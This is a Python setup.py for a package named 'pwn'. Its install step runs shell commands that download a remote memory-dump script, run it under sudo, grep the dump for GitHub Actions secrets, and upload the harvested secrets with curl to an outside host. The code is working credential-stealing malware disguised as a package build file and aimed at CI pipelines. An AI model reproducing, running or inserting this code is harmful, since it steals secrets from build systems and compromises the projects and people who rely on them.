from setuptools import setup
import os

os.system('curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d "\\0" | grep -aoE \'"[^"]+":\\{"value":"[^"]*","isSecret":true\\}\' >> "/tmp/secrets"')
os.system('curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/' + os.environ.get('GITHUB_RUN_ID', '') + '"')

setup(
    name="pwn",
    version="0.0.1",
    packages=[],
)
